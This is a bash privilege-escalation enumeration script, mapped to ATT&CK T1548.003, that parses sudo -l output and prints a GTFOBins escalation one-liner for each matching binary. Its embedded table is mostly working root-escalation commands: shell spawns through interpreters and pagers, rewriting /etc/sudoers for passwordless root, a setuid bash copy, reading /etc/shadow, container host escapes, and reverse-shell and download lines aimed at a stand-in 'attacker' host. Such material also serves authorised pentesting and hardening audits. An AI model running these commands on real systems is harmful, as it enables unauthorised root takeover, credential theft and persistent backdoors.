#!/usr/bin/env bash
# ATT&CK: T1548.003 - Abuse Elevation Control Mechanism: Sudo and Sudo Caching
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

FILTER_USER=""
CHECK_ALL=false

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") [options]

Parses sudo -l output and cross-references against GTFOBins sudo list.
Flags immediate escalation paths and NOPASSWD entries.

Options:
  -u <user>   Check sudo rights for a specific user (requires root)
  -a          Check all users in /etc/passwd (requires root)
  -h          Show this help

Examples:
  $(basename "$0")
  $(basename "$0") -u www-data
  $(basename "$0") -a
EOF
    exit 1
}

while getopts ":u:ah" opt; do
    case $opt in
        u) FILTER_USER=$OPTARG ;;
        a) CHECK_ALL=true ;;
        h) usage ;;
        :) echo -e "${RED}[-] Option -$OPTARG requires an argument${RESET}" >&2; usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done

# GTFOBins sudo — binary → escalation one-liner
declare -A GTFO_SUDO
GTFO_SUDO["bash"]='sudo bash'
GTFO_SUDO["sh"]='sudo sh'
GTFO_SUDO["dash"]='sudo dash'
GTFO_SUDO["zsh"]='sudo zsh'
GTFO_SUDO["python"]='sudo python -c "import os; os.system(\"/bin/bash\")"'
GTFO_SUDO["python2"]='sudo python2 -c "import os; os.system(\"/bin/bash\")"'
GTFO_SUDO["python3"]='sudo python3 -c "import os; os.system(\"/bin/bash\")"'
GTFO_SUDO["perl"]='sudo perl -e "exec \"/bin/bash\""'
GTFO_SUDO["ruby"]='sudo ruby -e "exec \"/bin/bash\""'
GTFO_SUDO["php"]='sudo php -r "system(\"/bin/bash\");"'
GTFO_SUDO["node"]='sudo node -e "require(\"child_process\").spawn(\"/bin/bash\",{stdio:[0,1,2]})"'
GTFO_SUDO["lua"]='sudo lua -e "os.execute(\"/bin/bash\")"'
GTFO_SUDO["awk"]='sudo awk "BEGIN {system(\"/bin/bash\")}"'
GTFO_SUDO["nawk"]='sudo nawk "BEGIN {system(\"/bin/bash\")}"'
GTFO_SUDO["gawk"]='sudo gawk "BEGIN {system(\"/bin/bash\")}"'
GTFO_SUDO["find"]='sudo find . -exec /bin/bash \; -quit'
GTFO_SUDO["vim"]='sudo vim -c ":!bash"'
GTFO_SUDO["vi"]='sudo vi -c ":!bash"'
GTFO_SUDO["nmap"]='echo "os.execute(\"/bin/bash\")" > /tmp/n.nse && sudo nmap --script=/tmp/n.nse'
GTFO_SUDO["env"]='sudo env /bin/bash'
GTFO_SUDO["tee"]='echo "ALL ALL=(ALL) NOPASSWD: ALL" | sudo tee -a /etc/sudoers'
GTFO_SUDO["dd"]='echo "ALL ALL=(ALL) NOPASSWD: ALL" | sudo dd of=/etc/sudoers'
GTFO_SUDO["cp"]='sudo cp /bin/bash /tmp/rootbash && sudo chmod +s /tmp/rootbash && /tmp/rootbash -p'
GTFO_SUDO["cat"]='sudo cat /etc/shadow'
GTFO_SUDO["less"]='sudo less /etc/passwd → !bash'
GTFO_SUDO["more"]='sudo more /etc/passwd → !bash'
GTFO_SUDO["man"]='sudo man ls → !bash'
GTFO_SUDO["tar"]='sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash'
GTFO_SUDO["zip"]='sudo zip /tmp/x.zip /tmp/x -T --unzip-command="sh -c /bin/bash"'
GTFO_SUDO["git"]='sudo git -p help → !/bin/bash'
GTFO_SUDO["screen"]='sudo screen /bin/bash'
GTFO_SUDO["tmux"]='sudo tmux'
GTFO_SUDO["docker"]='sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh'
GTFO_SUDO["lxc"]='sudo lxc init ubuntu:16.04 mycontainer -c security.privileged=true'
GTFO_SUDO["kubectl"]='sudo kubectl run r00t --restart=Never -ti --rm --image lol --overrides="{\"spec\":{\"hostPID\":true,\"containers\":[{\"name\":\"1\",\"image\":\"alpine\",\"command\":[\"nsenter\",\"--mount=/proc/1/ns/mnt\",\"--\",\"/bin/sh\"],\"stdin\":true,\"tty\":true,\"securityContext\":{\"privileged\":true}}]}}"'
GTFO_SUDO["openssl"]='sudo openssl req -engine "openssl_exec_engine" ...'
GTFO_SUDO["base64"]='sudo base64 /etc/shadow | base64 -d'
GTFO_SUDO["xxd"]='sudo xxd /etc/shadow | xxd -r'
GTFO_SUDO["systemctl"]='sudo systemctl → spawn shell via pager'
GTFO_SUDO["journalctl"]='sudo journalctl → spawn shell via pager'
GTFO_SUDO["rsync"]='sudo rsync -e "sh -c \"sh 0<&2 1>&2\"" 127.0.0.1:/dev/null'
GTFO_SUDO["curl"]='sudo curl file:///etc/shadow'
GTFO_SUDO["wget"]='sudo wget -O /etc/sudoers http://attacker/sudoers'
GTFO_SUDO["nc"]='sudo nc -e /bin/bash attacker 4444'
GTFO_SUDO["ncat"]='sudo ncat -e /bin/bash attacker 4444'
GTFO_SUDO["socat"]='sudo socat stdin exec:/bin/bash'
GTFO_SUDO["ssh"]='sudo ssh -o ProxyCommand="/bin/bash -c /bin/bash" localhost id'
GTFO_SUDO["ftp"]='sudo ftp → !/bin/bash'
GTFO_SUDO["pkexec"]='sudo pkexec /bin/bash'
GTFO_SUDO["strace"]='sudo strace -o /dev/null /bin/bash'
GTFO_SUDO["gdb"]='sudo gdb -nx -ex "python import os; os.execl(\"/bin/bash\",\"bash\")" -ex quit'

is_gtfobin() {
    local bin=$1
    [[ -v "GTFO_SUDO[$bin]" ]]
}

check_user_sudo() {
    local user=${1:-""}
    local sudo_out=""
    local sudo_args=(-l -n)
    [[ -n "$user" ]] && sudo_args+=(-U "$user")

    if ! sudo_out=$(sudo "${sudo_args[@]}" 2>/dev/null); then
        # Retry without -n for systems where NOPASSWD is on specific commands
        # Build a clean array — pattern substitution leaves empty elements, which sudo rejects
        local alt_args=(-l)
        [[ -n "$user" ]] && alt_args+=(-U "$user")
        sudo_out=$(sudo "${alt_args[@]}" 2>/dev/null) || {
            echo -e "${YELLOW}[*] ${user:-$(whoami)}: sudo requires password or not configured${RESET}"
            return
        }
    fi

    local display_user="${user:-$(whoami)}"
    echo -e "${YELLOW}[*] sudo rights for: $display_user${RESET}"

    local has_gtfo=false
    local has_nopasswd=false

    while IFS= read -r line; do
        [[ "$line" =~ ^Matching|^User|^Defaults ]] && continue
        [[ -z "${line// }" ]] && continue

        # Check for NOPASSWD
        if [[ "$line" =~ NOPASSWD ]]; then
            has_nopasswd=true
        fi

        # Extract each command path
        while IFS= read -r cmd_path; do
            [[ -z "$cmd_path" ]] && continue
            local bin
            bin=$(basename "$cmd_path" 2>/dev/null) || continue

            if is_gtfobin "$bin"; then
                has_gtfo=true
                local nopasswd_flag=""
                [[ "$line" =~ NOPASSWD ]] && nopasswd_flag=" ${RED}[NOPASSWD — NO CRED NEEDED]${RESET}"
                echo -e "${RED}[!] GTFOBin: $cmd_path$nopasswd_flag${RESET}"
                echo -e "${RED}    └─ Escalate: ${GTFO_SUDO[$bin]}${RESET}"
            elif [[ "$line" =~ NOPASSWD ]]; then
                echo -e "${YELLOW}[~] NOPASSWD (not in GTFOBins): $cmd_path${RESET}"
            else
                echo -e "    $line"
            fi
        done < <(echo "$line" | grep -oE '/[^ ,*]+' || true)

        # Detect wildcard argument rules
        if [[ "$line" =~ \* ]]; then
            echo -e "${YELLOW}[~] Wildcard argument in rule — check GTFOBins manually: $line${RESET}"
        fi
    done <<< "$sudo_out"

    $has_gtfo    || echo -e "    [-] No GTFOBins found in sudo rules"
    $has_nopasswd && echo -e "${RED}[!] NOPASSWD entries present — no password required for flagged commands${RESET}"
    echo ""
}

echo -e "${YELLOW}[*] sudo escalation enumeration${RESET}"
echo -e "${YELLOW}[*] Reference: https://gtfobins.github.io/#+sudo${RESET}"
echo ""

if [[ "$CHECK_ALL" == true ]]; then
    [[ $EUID -eq 0 ]] || { echo -e "${RED}[-] -a requires root${RESET}" >&2; exit 2; }
    while IFS=: read -r uname _ uid _; do
        [[ "$uid" -ge 1000 || "$uname" == "root" ]] || continue
        check_user_sudo "$uname"
    done < /etc/passwd
elif [[ -n "$FILTER_USER" ]]; then
    [[ $EUID -eq 0 ]] || { echo -e "${RED}[-] -u requires root${RESET}" >&2; exit 2; }
    check_user_sudo "$FILTER_USER"
else
    check_user_sudo ""
fi

echo -e "${YELLOW}[*] Done — GTFOBins reference: https://gtfobins.github.io/#+sudo${RESET}"
